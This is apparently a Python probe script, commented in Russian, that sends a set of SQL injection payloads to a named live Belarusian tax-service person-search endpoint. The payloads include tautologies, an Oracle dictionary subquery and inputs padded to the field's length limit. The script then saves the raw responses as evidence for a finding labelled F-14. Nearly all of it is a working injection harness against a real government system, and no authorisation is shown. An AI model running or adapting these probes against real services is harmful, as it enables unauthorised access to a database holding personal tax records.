"""Сырые ответы сервиса для характерных проб F-14.

Снимает статус, размер, время отклика и начало тела ответа — чтобы в отчёте
опираться на фактические байты, а не на пересказ.

    python3 bodies.py            → data/grp/probe_bodies.json
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, request  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
DATA = os.path.join(ROOT, 'data', 'grp')
FIO = 'Тест Тест Тест'


def pad(payload, total):
    """Дополнить payload пробелами до ровно total байт (хвост съедает --)."""
    return payload + ' ' * max(0, total - len(payload))


PROBES = [
    ('baseline: несуществующий УНП', '111111111'),
    ('истинное условие', "x' OR 1=1 --"),
    ('ложное условие', "x' OR 1=2 --"),
    ('отброшенный символ >', "x' OR 1>0 OR '1'='1"),
    ('незакрытая кавычка', "x' OR 1=1'"),
    ('конкатенация ||', "x' OR 'a'||'b'='ab'"),
    ('точка с запятой', "x' OR 1=1; OR '1'='1"),
    ('подзапрос по словарю', "x' OR (SELECT COUNT(*) FROM USER_TABLES)>0 --"),
    ('поле на границе лимита (100 B)', pad("x' OR 1=1 --", 100)),
    ('поле за лимитом (101 B)', pad("x' OR 1=1 --", 101)),
]


def main():
    rows = []
    for label, payload in PROBES:
        frame = build_frame(FIO, payload)
        st, data, elapsed = request(frame, timeout=45)
        text = data.decode('utf8', 'replace')
        rows.append({
            'label': label,
            'payload': payload,
            'payloadBytes': len(payload),
            'status': st,
            'bytes': len(data),
            'seconds': round(elapsed, 2),
            'body': text[:260],
        })
        print('%-34s %3d B  %5.2f s  %s' % (label[:34], len(data), elapsed, st), flush=True)

    out = {
        'generatedAt': rows and __import__('datetime').datetime.utcnow().isoformat() + 'Z',
        'target': 'https://grp.nalog.gov.by/findPerson/dispatch/SearchDataAction',
        'rows': rows,
    }
    path = os.path.join(DATA, 'probe_bodies.json')
    with open(path, 'w', encoding='utf8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
